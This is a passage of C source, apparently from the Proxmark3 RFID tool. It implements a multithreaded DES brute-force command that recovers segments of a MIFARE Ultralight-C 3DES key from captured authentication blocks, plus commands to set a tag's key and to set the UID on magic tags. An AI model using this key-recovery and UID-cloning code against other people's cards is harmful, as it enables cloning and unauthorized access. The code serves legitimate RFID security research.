    uint32_t r = (uint32_t)ip_block;

    for (int i = 0; i < 16; i++) {
        uint64_t k = decrypt ? sk[15 - i] : sk[i];
        uint32_t nr = l ^ mfulc_desbrute_f(r, k);
        l = r;
        r = nr;
    }
    return ((uint64_t)r << 32) | l;
}

static uint64_t mfulc_desbrute_des(uint64_t block, const uint64_t sk[16], bool decrypt) {
    uint64_t t = mfulc_desbrute_perm(block, 64, MFULC_DES_IP, 64);
    t = mfulc_desbrute_des_rounds(t, sk, decrypt);
    return mfulc_desbrute_perm(t, 64, MFULC_DES_FP, 64);
}

static uint64_t mfulc_desbrute_tdea2_dec_ip(uint64_t ip_block, const uint64_t k1_sk[16], const uint64_t k2_sk[16]) {
    uint64_t t = mfulc_desbrute_des_rounds(ip_block, k1_sk, true);
    t = mfulc_desbrute_des_rounds(t, k2_sk, false);
    t = mfulc_desbrute_des_rounds(t, k1_sk, true);
    return mfulc_desbrute_perm(t, 64, MFULC_DES_FP, 64);
}

static void mfulc_desbrute_format_duration(uint64_t seconds, char *buf, size_t buflen) {
    unsigned int h = (unsigned int)(seconds / 3600);
    unsigned int m = (unsigned int)((seconds / 60) % 60);
    unsigned int s = (unsigned int)(seconds % 60);

    if (h > 99) {
        snprintf(buf, buflen, ">99h");
    } else if (h > 0) {
        snprintf(buf, buflen, "%02u:%02u:%02u", h, m, s);
    } else {
        snprintf(buf, buflen, "%02u:%02u", m, s);
    }
}

static void mfulc_desbrute_progress_bar(double pct, char *buf, size_t buflen) {
    const int width = 28;
    int filled = (int)((pct / 100.0) * width);

    if (filled < 0) filled = 0;
    if (filled > width) filled = width;
    if (buflen < (size_t)width + 3) {
        if (buflen > 0) buf[0] = '\0';
        return;
    }

    buf[0] = '[';
    for (int i = 0; i < width; i++) {
        buf[i + 1] = i < filled ? '#' : '.';
    }
    buf[width + 1] = ']';
    buf[width + 2] = '\0';
}

static const char *mfulc_desbrute_progress_color(double pct) {
    if (pct >= 90.0) {
        return "\x1b[32m";
    }
    if (pct >= 50.0) {
        return "\x1b[33m";
    }
    return "\x1b[36m";
}

static void mfulc_desbrute_compute_sk_tables(const uint8_t base_half[8], int var_offset, uint64_t sk_base[16], uint64_t sk_contrib[28 * 16]) {
    uint8_t half[8] = {0};

    memcpy(half, base_half, sizeof(half));
    half[var_offset] = 0;
    half[var_offset + 1] = 0;
    half[var_offset + 2] = 0;
    half[var_offset + 3] = 0;
    mfulc_desbrute_keyschedule(mfulc_desbrute_be64(half), sk_base);

    for (int bit = 0; bit < 28; bit++) {
        uint8_t tmp[8] = {0};
        int byte_in_half = bit / 7;
        int bit_in_byte = bit % 7;
        uint64_t bit_sk[16] = {0};

        tmp[var_offset + byte_in_half] = (uint8_t)(1u << (bit_in_byte + 1));
        mfulc_desbrute_keyschedule(mfulc_desbrute_be64(tmp), bit_sk);

        for (int round = 0; round < 16; round++) {
            sk_contrib[(bit * 16) + round] = bit_sk[round];
        }
    }
}

static void mfulc_desbrute_make_candidate_sk(const mfulc_desbrute_thread_args_t *args, uint32_t idx, uint64_t cand_sk[16]) {
    memcpy(cand_sk, args->cand_sk_base, sizeof(args->cand_sk_base));

    for (int bit = 0; bit < 28; bit++) {
        if ((idx >> bit) & 1u) {
            const uint64_t *contrib = &args->cand_sk_contrib[bit * 16];
            for (int round = 0; round < 16; round++) {
                cand_sk[round] ^= contrib[round];
            }
        }
    }
}

static void mfulc_desbrute_update_candidate_sk(const mfulc_desbrute_thread_args_t *args, uint32_t old_idx, uint32_t new_idx, uint64_t cand_sk[16]) {
    uint32_t changed = old_idx ^ new_idx;

    while (changed != 0) {
        int bit = __builtin_ctz(changed);
        const uint64_t *contrib = &args->cand_sk_contrib[bit * 16];

        for (int round = 0; round < 16; round++) {
            cand_sk[round] ^= contrib[round];
        }
        changed &= changed - 1;
    }
}

static bool mfulc_desbrute_valid_lfsr_ulcg(uint64_t x64) {
    x64 = BSWAP_64(x64);
    uint16_t x16 = x64 >> 48;
    x16 = (uint16_t)(x16 << 15 | ((x16 >> 1) ^ ((x16 >> 3 ^ x16 >> 4 ^ x16 >> 6) & 1)));
    if (x16 != ((x64 >> 32) & 0xFFFF)) return false;
    x16 = (uint16_t)(x16 << 15 | ((x16 >> 1) ^ ((x16 >> 3 ^ x16 >> 4 ^ x16 >> 6) & 1)));
    if (x16 != ((x64 >> 16) & 0xFFFF)) return false;
    x16 = (uint16_t)(x16 << 15 | ((x16 >> 1) ^ ((x16 >> 3 ^ x16 >> 4 ^ x16 >> 6) & 1)));
    return x16 == (x64 & 0xFFFF);
}

static bool mfulc_desbrute_valid_lfsr_mfc(uint64_t x64) {
    x64 = BSWAP_64(x64);
    uint16_t x16 = x64 & 0xFFFF;
    for (int i = 0; i < 16; i++) x16 = (uint16_t)(x16 >> 1 | (x16 ^ x16 >> 2 ^ x16 >> 3 ^ x16 >> 5) << 15);
    if (x16 != ((x64 >> 16) & 0xFFFF)) return false;
    for (int i = 0; i < 16; i++) x16 = (uint16_t)(x16 >> 1 | (x16 ^ x16 >> 2 ^ x16 >> 3 ^ x16 >> 5) << 15);
    if (x16 != ((x64 >> 32) & 0xFFFF)) return false;
    for (int i = 0; i < 16; i++) x16 = (uint16_t)(x16 >> 1 | (x16 ^ x16 >> 2 ^ x16 >> 3 ^ x16 >> 5) << 15);
    return x16 == ((x64 >> 48) & 0xFFFF);
}

static bool mfulc_desbrute_valid_lfsr(uint64_t x64, mfulc_desbrute_lfsr_t lfsr_type) {
    switch (lfsr_type) {
        case MFULC_DESBRUTE_LFSR_ULCG:
            return mfulc_desbrute_valid_lfsr_ulcg(x64);
        case MFULC_DESBRUTE_LFSR_MFC:
            return mfulc_desbrute_valid_lfsr_mfc(x64);
        case MFULC_DESBRUTE_LFSR_UNDEF:
        default:
            return false;
    }
}

static mfulc_desbrute_lfsr_t mfulc_desbrute_detect_lfsr_type(const uint8_t init_ciphertext[8]) {
    uint64_t zero_sk[16] = {0};
    uint64_t x_be;

    mfulc_desbrute_keyschedule(0, zero_sk);
    x_be = mfulc_desbrute_des(mfulc_desbrute_be64(init_ciphertext), zero_sk, true);
    uint64_t x = BSWAP_64(x_be);
    if (mfulc_desbrute_valid_lfsr_ulcg(x)) {
        return MFULC_DESBRUTE_LFSR_ULCG;
    }
    if (mfulc_desbrute_valid_lfsr_mfc(x)) {
        return MFULC_DESBRUTE_LFSR_MFC;
    }
    return MFULC_DESBRUTE_LFSR_UNDEF;
}

static void mfulc_desbrute_fill_candidate(uint8_t key[16], const uint8_t base_key[16], int key_mode, uint32_t idx) {
    memcpy(key, base_key, 16);
    int seg_offset = key_mode * 4;
    key[seg_offset] = (uint8_t)(((idx) & 0x7F) << 1);
    key[seg_offset + 1] = (uint8_t)(((idx >> 7) & 0x7F) << 1);
    key[seg_offset + 2] = (uint8_t)(((idx >> 14) & 0x7F) << 1);
    key[seg_offset + 3] = (uint8_t)(((idx >> 21) & 0x7F) << 1);
}

static void mfulc_desbrute_candidate_batch(uint32_t start, uint32_t idx[4]) {
    union vec lanes = vec_uadd(vec_u1(start), vec_u(0, 1, 2, 3));
    for (int i = 0; i < 4; i++) {
        idx[i] = lanes.elem.u[i];
    }
}

static bool mfulc_desbrute_test_candidate_sk(const mfulc_desbrute_thread_args_t *args, const uint64_t cand_sk[16]) {
    uint64_t out_be;
    const uint64_t *k1_sk;
    const uint64_t *k2_sk;

    k1_sk = args->candidate_in_k1 ? cand_sk : args->fixed_sk;
    k2_sk = args->candidate_in_k1 ? args->fixed_sk : cand_sk;
    out_be = mfulc_desbrute_tdea2_dec_ip(args->ciphertext_ip_block, k1_sk, k2_sk);

    bool match = false;
    if (args->is_reader_mode) {
        uint64_t init_be = mfulc_desbrute_tdea2_dec_ip(args->init_ip_block, k1_sk, k2_sk);
        uint64_t rotated_init_be = (init_be << 8) | (init_be >> 56);

        match = (out_be ^ args->prev_ciphertext_be) == rotated_init_be;
    } else {
        match = mfulc_desbrute_valid_lfsr(BSWAP_64(out_be), args->lfsr_type);
    }
    return match;
}

static void *mfulc_desbrute_worker(void *arg) {
    mfulc_desbrute_worker_args_t *ctx = arg;

    uint32_t candidate[4] = {0};
    uint32_t last_candidate = 0;
    uint64_t cand_sk[16] = {0};
    bool have_candidate_sk = false;

    ctx->progress = ctx->args.start;
    for (uint32_t idx = ctx->args.start; idx < ctx->args.end; idx += 4) {
        if (ctx->shared->found || ctx->shared->aborted) {
            break;
        }
        if ((idx & 0x3FF) == 0) {
            ctx->progress = idx;
        }
        if (ctx->args.thread_id == 0 && ((idx & 0x3FFFF) == 0) && kbd_enter_pressed()) {
            ctx->shared->aborted = true;
            break;
        }

        mfulc_desbrute_candidate_batch(idx, candidate);
        for (int lane = 0; lane < 4; lane++) {
            if (candidate[lane] >= ctx->args.end) {
                break;
            }

            if (have_candidate_sk) {
                mfulc_desbrute_update_candidate_sk(&ctx->args, last_candidate, candidate[lane], cand_sk);
            } else {
                mfulc_desbrute_make_candidate_sk(&ctx->args, candidate[lane], cand_sk);
                have_candidate_sk = true;
            }
            last_candidate = candidate[lane];

            if (mfulc_desbrute_test_candidate_sk(&ctx->args, cand_sk)) {
                ctx->shared->found_idx = candidate[lane];
                mfulc_desbrute_fill_candidate(ctx->shared->found_key, ctx->args.base_key, ctx->args.key_mode, candidate[lane]);
                ctx->progress = candidate[lane] + 1;
                ctx->shared->found = true;
                ctx->done = true;
                return NULL;
            }
        }
    }
    ctx->progress = ctx->shared->found || ctx->shared->aborted ? ctx->progress : ctx->args.end;
    ctx->done = true;
    return NULL;
}

static int CmdHF14AMfUCDesBrute(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu desbrute",
                  "Recover one 4-byte segment of a MIFARE Ultralight-C 2TDEA key from known authentication ciphertexts.",
                  "hf mfu desbrute --counterfeit --null F35C740106ECED87 --target E9E0DC67B35919FC --key 00000000000000000000000000000000 --segment 2\n"
                  "hf mfu desbrute --counterfeit --null 49C1603621CCAA72 --target 8122262EF5FA8DEB --key 48444C4A4044524200000000544E5846 --segment 3\n"
                  "hf mfu desbrute --reader --erndb EC9C5CF763244367 --cryptogram 2283BFE8DEBE1780922327794D0706EF --key 48444C4A4044524200000000544E5846 --segment 3");

    void *argtable[] = {
        arg_param_begin,
        arg_lit0("c", "counterfeit", "Counterfeit nonce mode: --null and --target are ERndB blocks"),
        arg_lit0("r", "reader", "Reader nonce mode: --erndb and --cryptogram are sniffed authentication blocks"),
        arg_str0(NULL, "null", "<hex>", "Null-key ERndB, 8 hex bytes"),
        arg_str0(NULL, "target", "<hex>", "Target-key ERndB, 8 hex bytes"),
        arg_str0(NULL, "erndb", "<hex>", "Reader mode ERndB, 8 hex bytes"),
        arg_str0(NULL, "cryptogram", "<hex>", "Reader mode ERndA|ERndB', 16 hex bytes"),
        arg_str1("k", "key", "<hex>", "Base 3DES key, 16 hex bytes"),
        arg_int1("s", "segment", "<1..4>", "4-byte key segment to brute force"),
        arg_int0("t", "threads", "<n>", "Worker threads ( default: all logical CPUs )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    bool counterfeit_mode = arg_get_lit(ctx, 1);
    bool reader_mode = arg_get_lit(ctx, 2);
    uint8_t init_ciphertext[8] = {0};
    uint8_t ciphertext[8] = {0};
    uint8_t prev_ciphertext[8] = {0};
    uint8_t tmp_blocks[16] = {0};
    uint8_t base_key[16] = {0};
    int init_len = 0;
    int ciphertext_len = 0;
    int tmp_len = 0;
    int key_len = 0;

    if (counterfeit_mode) {
        CLIGetHexWithReturn(ctx, 3, init_ciphertext, &init_len);
        CLIGetHexWithReturn(ctx, 4, ciphertext, &ciphertext_len);
    }
    if (reader_mode) {
        CLIGetHexWithReturn(ctx, 5, init_ciphertext, &init_len);
        CLIGetHexWithReturn(ctx, 6, tmp_blocks, &tmp_len);
        memcpy(prev_ciphertext, tmp_blocks, 8);
        memcpy(ciphertext, tmp_blocks + 8, 8);
    }
    CLIGetHexWithReturn(ctx, 7, base_key, &key_len);
    int segment = arg_get_int_def(ctx, 8, 0);
    int threads = arg_get_int_def(ctx, 9, num_CPUs());
    CLIParserFree(ctx);

    if (counterfeit_mode == reader_mode) {
        PrintAndLogEx(WARNING, "Select exactly one mode: --counterfeit or --reader");
        return PM3_EINVARG;
    }
    if (init_len != 8 || key_len != 16 || (counterfeit_mode && ciphertext_len != 8) || (reader_mode && tmp_len != 16)) {
        PrintAndLogEx(WARNING, "Invalid input length. Blocks are 8 bytes, reader cryptogram is 16 bytes, key is 16 bytes");
        return PM3_EINVARG;
    }
    if (segment < 1 || segment > 4) {
        PrintAndLogEx(WARNING, "Segment must be 1..4");
        return PM3_EINVARG;
    }
    if (threads < 1) {
        threads = 1;
    }
    int max_threads = num_CPUs();
    if (threads > max_threads) {
        PrintAndLogEx(INFO, "Capping threads at available CPU count ( %d )", max_threads);
        threads = max_threads;
    }

    mfulc_desbrute_lfsr_t lfsr_type = MFULC_DESBRUTE_LFSR_UNDEF;
    if (counterfeit_mode) {
        lfsr_type = mfulc_desbrute_detect_lfsr_type(init_ciphertext);
        if (lfsr_type == MFULC_DESBRUTE_LFSR_UNDEF) {
            PrintAndLogEx(WARNING, "LFSR detection failed");
            return PM3_ESOFT;
        }
        PrintAndLogEx(INFO, "LFSR detection: %s", lfsr_type == MFULC_DESBRUTE_LFSR_ULCG ? "ULCG" : "MFC ( USCUID-UL/FJ8010 )");
    }

    pthread_t *tids = calloc(threads, sizeof(pthread_t));
    mfulc_desbrute_worker_args_t *worker_args = calloc(threads, sizeof(*worker_args));
    if (tids == NULL || worker_args == NULL) {
        free(tids);
        free(worker_args);
        return PM3_EMALLOC;
    }

    mfulc_desbrute_shared_t shared = {0};
    uint64_t start_ms = msclock();
    uint32_t total = 1UL << 28;
    uint32_t chunk = total / (uint32_t)threads;
    uint32_t remainder = total % (uint32_t)threads;
    uint32_t current = 0;

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("MFU DESBRUTE"));
    PrintAndLogEx(INFO, "Mode....... " _YELLOW_("%s"), counterfeit_mode ? "counterfeit nonce" : "reader nonce");
    PrintAndLogEx(INFO, "Segment.... " _YELLOW_("%d") " ( key bytes " _YELLOW_("%d..%d") " )", segment, (segment - 1) * 4, ((segment - 1) * 4) + 3);
    PrintAndLogEx(INFO, "Keyspace... " _YELLOW_("2^28") " = " _YELLOW_("%" PRIu32) " candidates", total);
    PrintAndLogEx(INFO, "Threads.... " _YELLOW_("%d") " / " _YELLOW_("%d") " logical CPUs", threads, max_threads);
    PrintAndLogEx(INFO, "Base key... " _GREEN_("%s"), sprint_hex_inrow(base_key, sizeof(base_key)));
    if (counterfeit_mode) {
        PrintAndLogEx(INFO, "Null ERndB. " _GREEN_("%s"), sprint_hex_inrow(init_ciphertext, sizeof(init_ciphertext)));
        PrintAndLogEx(INFO, "Target..... " _GREEN_("%s"), sprint_hex_inrow(ciphertext, sizeof(ciphertext)));
        PrintAndLogEx(INFO, "LFSR....... " _YELLOW_("%s"), lfsr_type == MFULC_DESBRUTE_LFSR_ULCG ? "ULCG" : "MFC ( USCUID-UL/FJ8010 )");
    } else {
        PrintAndLogEx(INFO, "ERndB...... " _GREEN_("%s"), sprint_hex_inrow(init_ciphertext, sizeof(init_ciphertext)));
        PrintAndLogEx(INFO, "ERndA|B'... " _GREEN_("%s"), sprint_hex_inrow(tmp_blocks, sizeof(tmp_blocks)));
    }
    PrintAndLogEx(INFO, "Engine..... " _CYAN_("DES SP table + subkey contribution tables + vec candidate lanes"));
    PrintAndLogEx(INFO, "Abort...... " _YELLOW_("press Enter"));
    PrintAndLogEx(NORMAL, "");

    for (int i = 0; i < threads; i++) {
        mfulc_desbrute_worker_args_t *wa = &worker_args[i];

        wa->args.start = current;
        wa->args.end = current + chunk + (i == threads - 1 ? remainder : 0);
        wa->progress = wa->args.start;
        wa->done = false;
        wa->args.key_mode = segment - 1;
        wa->args.candidate_in_k1 = wa->args.key_mode < 2;
        wa->args.var_offset = wa->args.candidate_in_k1 ? ((wa->args.key_mode % 2) * 4) : (((wa->args.key_mode - 2) % 2) * 4);
        wa->args.lfsr_type = lfsr_type;
        wa->args.is_reader_mode = reader_mode;
        wa->args.thread_id = i;
        memcpy(wa->args.init_ciphertext, init_ciphertext, sizeof(init_ciphertext));
        memcpy(wa->args.prev_ciphertext, prev_ciphertext, sizeof(prev_ciphertext));
        memcpy(wa->args.ciphertext, ciphertext, sizeof(ciphertext));
        memcpy(wa->args.base_key, base_key, sizeof(base_key));
        wa->args.init_ip_block = mfulc_desbrute_perm(mfulc_desbrute_be64(init_ciphertext), 64, MFULC_DES_IP, 64);
        wa->args.prev_ciphertext_be = mfulc_desbrute_be64(prev_ciphertext);
        wa->args.ciphertext_ip_block = mfulc_desbrute_perm(mfulc_desbrute_be64(ciphertext), 64, MFULC_DES_IP, 64);
        mfulc_desbrute_keyschedule(
            mfulc_desbrute_be64(wa->args.candidate_in_k1 ? base_key + 8 : base_key),
            wa->args.fixed_sk
        );
        mfulc_desbrute_compute_sk_tables(
            wa->args.candidate_in_k1 ? base_key : base_key + 8,
            wa->args.var_offset,
            wa->args.cand_sk_base,
            wa->args.cand_sk_contrib
        );
        wa->shared = &shared;
        current = wa->args.end;

        if (pthread_create(&tids[i], NULL, mfulc_desbrute_worker, wa) != 0) {
            shared.aborted = true;
            threads = i;
            PrintAndLogEx(WARNING, "Failed creating worker thread");
            break;
        }
    }

    while (true) {
        uint64_t checked = 0;
        bool all_done = true;

        for (int i = 0; i < threads; i++) {
            uint32_t p = worker_args[i].progress;
            if (p < worker_args[i].args.start) {
                p = worker_args[i].args.start;
            }
            if (p > worker_args[i].args.end) {
                p = worker_args[i].args.end;
            }
            checked += (uint64_t)(p - worker_args[i].args.start);
            if (worker_args[i].done == false) {
                all_done = false;
            }
        }

        uint64_t elapsed_now_ms = msclock() - start_ms;
        double elapsed_s = elapsed_now_ms > 0 ? elapsed_now_ms / 1000.0 : 0.001;
        double speed = checked / elapsed_s;
        double pct = ((double)checked * 100.0) / (double)total;
        uint64_t eta_s = 0;
        char eta[16] = {0};
        char elapsed[16] = {0};
        char bar[32] = {0};

        if (pct > 100.0) pct = 100.0;
        if (speed > 0.0 && checked < total) {
            eta_s = (uint64_t)(((double)total - (double)checked) / speed);
        }
        mfulc_desbrute_format_duration(eta_s, eta, sizeof(eta));
        mfulc_desbrute_format_duration(elapsed_now_ms / 1000, elapsed, sizeof(elapsed));
        mfulc_desbrute_progress_bar(pct, bar, sizeof(bar));

        PrintAndLogEx(INPLACE, "%s%s" AEND " " _YELLOW_("%6.2f") "%%  checked " _CYAN_("%" PRIu64) "/" _CYAN_("%" PRIu32) "  " _GREEN_("%.0f keys/s") "  elapsed " _YELLOW_("%s") "  ETA " _YELLOW_("%s"),
                      mfulc_desbrute_progress_color(pct), bar, pct, checked, total, speed, elapsed, eta);

        if (all_done || shared.found || shared.aborted) {
            break;
        }
        if (kbd_enter_pressed()) {
            shared.aborted = true;
            break;
        }
        msleep(250);
    }
    PrintAndLogEx(NORMAL, "");

    for (int i = 0; i < threads; i++) {
        pthread_join(tids[i], NULL);
    }

    uint64_t elapsed_ms = msclock() - start_ms;
    free(tids);
    free(worker_args);

    if (shared.aborted) {
        PrintAndLogEx(WARNING, "Aborted");
        return PM3_EOPABORTED;
    }
    if (shared.found) {
        PrintAndLogEx(SUCCESS, "Found key index: " _YELLOW_("%" PRIu32), shared.found_idx);
        PrintAndLogEx(SUCCESS, "Full key: " _GREEN_("%s"), sprint_hex_inrow(shared.found_key, sizeof(shared.found_key)));
        PrintAndLogEx(INFO, "Time spent " _YELLOW_("%.1fs"), elapsed_ms / 1000.0);
        return PM3_SUCCESS;
    }

    PrintAndLogEx(WARNING, "Key segment not found");
    PrintAndLogEx(INFO, "Time spent " _YELLOW_("%.1fs"), elapsed_ms / 1000.0);
    return PM3_ESOFT;
}

/**
A test function to validate that the polarssl-function works the same
was as the openssl-implementation.
Commented out, since it requires openssl

static int CmdTestDES(const char * cmd)
{
    uint8_t key[16] = {0x00};

    memcpy(key,key3_3des_data,16);
    DES_cblock RndA, RndB;

    PrintAndLogEx(NORMAL, "----------OpenSSL DES implementation----------");
    {
        uint8_t e_RndB[8] = {0x00};
        unsigned char RndARndB[16] = {0x00};

        DES_cblock iv = { 0 };
        DES_key_schedule ks1,ks2;
        DES_cblock key1,key2;

        memcpy(key,key3_3des_data,16);
        memcpy(key1,key,8);
        memcpy(key2,key+8,8);


        DES_set_key((DES_cblock *)key1,&ks1);
        DES_set_key((DES_cblock *)key2,&ks2);

        DES_random_key(&RndA);
        PrintAndLogEx(NORMAL, "     RndA:%s",sprint_hex(RndA, 8));
        PrintAndLogEx(NORMAL, "     e_RndB:%s",sprint_hex(e_RndB, 8));
        //void DES_ede2_cbc_encrypt(const unsigned char *input,
        //    unsigned char *output, long length, DES_key_schedule *ks1,
        //    DES_key_schedule *ks2, DES_cblock *ivec, int enc);
        DES_ede2_cbc_encrypt(e_RndB,RndB,sizeof(e_RndB),&ks1,&ks2,&iv,0);

        PrintAndLogEx(NORMAL, "     RndB:%s",sprint_hex(RndB, 8));
        rol(RndB,8);
        memcpy(RndARndB,RndA,8);
        memcpy(RndARndB+8,RndB,8);
        PrintAndLogEx(NORMAL, "     RA+B:%s",sprint_hex(RndARndB, 16));
        DES_ede2_cbc_encrypt(RndARndB,RndARndB,sizeof(RndARndB),&ks1,&ks2,&e_RndB,1);
        PrintAndLogEx(NORMAL, "enc(RA+B):%s",sprint_hex(RndARndB, 16));

    }
    PrintAndLogEx(NORMAL, "----------PolarSSL implementation----------");
    {
        uint8_t random_a[8]     = { 0 };
        uint8_t enc_random_a[8] = { 0 };
        uint8_t random_b[8]     = { 0 };
        uint8_t enc_random_b[8] = { 0 };
        uint8_t random_a_and_b[16] = { 0 };
        des3_context ctx        = { 0 };

        memcpy(random_a, RndA,8);

        uint8_t output[8]       = { 0 };
        uint8_t iv[8]           = { 0 };

        PrintAndLogEx(NORMAL, "     RndA  :%s",sprint_hex(random_a, 8));
        PrintAndLogEx(NORMAL, "     e_RndB:%s",sprint_hex(enc_random_b, 8));

        des3_set2key_dec(&ctx, key);

        des3_crypt_cbc(&ctx      // des3_context *ctx
            , DES_DECRYPT        // int mode
            , sizeof(random_b)   // size_t length
            , iv                 // unsigned char iv[8]
            , enc_random_b       // const unsigned char *input
            , random_b           // unsigned char *output
            );

        PrintAndLogEx(NORMAL, "     RndB:%s",sprint_hex(random_b, 8));

        rol(random_b,8);
        memcpy(random_a_and_b  ,random_a,8);
        memcpy(random_a_and_b+8,random_b,8);

        PrintAndLogEx(NORMAL, "     RA+B:%s",sprint_hex(random_a_and_b, 16));

        des3_set2key_enc(&ctx, key);

        des3_crypt_cbc(&ctx          // des3_context *ctx
            , DES_ENCRYPT            // int mode
            , sizeof(random_a_and_b)   // size_t length
            , enc_random_b           // unsigned char iv[8]
            , random_a_and_b         // const unsigned char *input
            , random_a_and_b         // unsigned char *output
            );

        PrintAndLogEx(NORMAL, "enc(RA+B):%s",sprint_hex(random_a_and_b, 16));
    }
    return 0;
}
**/

//
// Mifare Ultralight C/AES - Set keys
//
static int CmdHF14AMfUSetKey(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu setkey",
                  "Set the 3DES key on MIFARE Ultralight C tag and the AES keys on Ultralight AES. \n"
                  "Note: AUTH0 must allow unauthenticated writes to the key blocks\n"
                  "UL-AES:\n"
                  "  New Key index 0... DataProtKey ( default )\n"
                  "  New Key index 1... UIDRetrKey\n",
                  "hf mfu setkey --key 49454D4B41455242214E4143554F5946\n"
                  "hf mfu setkey --key <16 hex bytes> --idx <0..1>"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "New key ( 16 hex bytes )"),
        arg_int0("i", "idx", "<0..1>", "New key index ( def: 0 ), only for UL-AES"),
        arg_lit0("l", NULL, "Swap entered keys' endianness"),
        arg_str0(NULL, "usekey", "<hex>", "Current UL-C 3DES or UL-AES DataProt key ( 16 hex bytes )"),
        arg_lit0(NULL, "schann", "use secure channel. Must have usekey"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    uint8_t *auth_key_ptr = authenticationkey;
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    int key_index = arg_get_int_def(ctx, 2, 0);
    bool swap_endian = arg_get_lit(ctx, 3);
    int use_ak_len = 0;
    uint8_t use_authenticationkey[16] = {0x00};
    uint8_t *use_auth_key_ptr = use_authenticationkey;
    CLIGetHexWithReturn(ctx, 4, use_authenticationkey, &use_ak_len);
    bool use_schann = arg_get_lit(ctx, 5);
    CLIParserFree(ctx);

    if (ak_len != 16) {
        PrintAndLogEx(WARNING, "Key must be 16 hex bytes");
        return PM3_EINVARG;
    }
    if (key_index < 0 || key_index > 1) {
        PrintAndLogEx(WARNING, "Invalid key index");
        return PM3_EINVARG;
    }

    bool has_auth_key = false;
    if (use_ak_len == 16) {
        has_auth_key = true;
    } else if (use_ak_len != 0) {
        PrintAndLogEx(WARNING, "usekey must be 16 hex bytes\n");
        return PM3_EINVARG;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with usekey");
        return PM3_EINVARG;
    }

    uint64_t tagtype = GetHF14AMfU_Type();
    if (tagtype == MFU_TT_UL_ERROR) {
        return PM3_ESOFT;
    }
    if ((tagtype & (MFU_TT_UL_C | MFU_TT_UL_AES)) == 0) {
        PrintAndLogEx(WARNING, "Tag is not Ultralight C or Ultralight AES");
        return PM3_ESOFT;
    }

    // Swap endianness
    // Beware, inverse condition! Key not used for authentication here
    // if key not swapped by user, we need to swap it to write it in memory
    if (swap_endian == false) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
        } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
        }
    }

    // Swap endianness of usekey
    if (swap_endian) {
        if (use_ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                use_auth_key_ptr = SwapEndian64(use_authenticationkey, use_ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                use_auth_key_ptr = SwapEndian64(use_authenticationkey, use_ak_len, 16);
            }
        }
    }

    if (has_auth_key) {
        if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
            PrintAndLogEx(INFO, "Using 3des... " _GREEN_("%s"), sprint_hex_inrow(use_authenticationkey, use_ak_len));
        } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
            PrintAndLogEx(INFO, "Using aes...  " _GREEN_("%s"), sprint_hex_inrow(use_authenticationkey, use_ak_len));
        }
    }

    mful_setkey_t packet = {
        .has_auth_key = has_auth_key,
        .use_schann = use_schann,
        .key_index = key_index,
        .keytype = ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) ? 1 : 3, // 1=ULC 3=ULAES
    };
    if (has_auth_key) {
        memcpy(packet.auth_key, use_auth_key_ptr, 16);
    }
    memcpy(packet.key, auth_key_ptr, 16);

    clearCommandBuffer();
    PacketResponseNG resp;

    SendCommandNG(CMD_HF_MIFAREU_SETKEY, (uint8_t *)&packet, sizeof(packet));
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_SETKEY, &resp, 1500) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        return PM3_ETIMEOUT;
    }
    if (resp.status == PM3_SUCCESS) {
        PrintAndLogEx(INFO, "New key...    " _GREEN_("%s"), sprint_hex_inrow(authenticationkey, sizeof(authenticationkey)));
    } else {
        PrintAndLogEx(WARNING, "Failed writing key");
        return PM3_ESOFT;
    }
    return PM3_SUCCESS;
}

//
// Magic UL / UL-C tags  - Set UID
//
static int CmdHF14AMfUCSetUid(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu setuid",
                  "Set UID on MIFARE Ultralight tag.\n"
                  "This only works for `magic Ultralight` tags.",
                  "hf mfu setuid --uid 11223344556677"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("u", "uid", "<hex>", "New UID ( 7 hex bytes )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int u_len = 0;
    uint8_t uid[7] = {0x00};
    CLIGetHexWithReturn(ctx, 1, uid, &u_len);
    CLIParserFree(ctx);

    if (u_len != 7) {
        PrintAndLogEx(WARNING, "UID must be 7 hex bytes");
        return PM3_EINVARG;
    }

    PrintAndLogEx(INFO, "Please ignore possible transient BCC warnings");
    mful_readblock_t packetr = {
        .use_schann = false,
        .keytype = 0,
        .keylen = 0,
        .num_of_blocks = 1,
    };
    mful_writeblock_t packetw = {
        .keytype = 0,
        .use_schann = false,
        .keylen = 0,
    };

    // read block 2
    packetr.block_no = 2;
    PacketResponseNG resp;
    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_READBL, (uint8_t *)&packetr, sizeof(packetr));
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_READBL, &resp, 1500) == false) {
        PrintAndLogEx(WARNING, "Command execute timeout");
        return PM3_ETIMEOUT;
    }

    // save old block2.
    uint8_t oldblock2[4] = {0x00};
    memcpy(oldblock2, resp.data.asBytes, 4);

    // Enforce bad BCC handling temporarily as BCC will be wrong between
    // block 1 write and block2 write
    hf14a_config_t config;
    SendCommandNG(CMD_HF_ISO14443A_GET_CONFIG, NULL, 0);
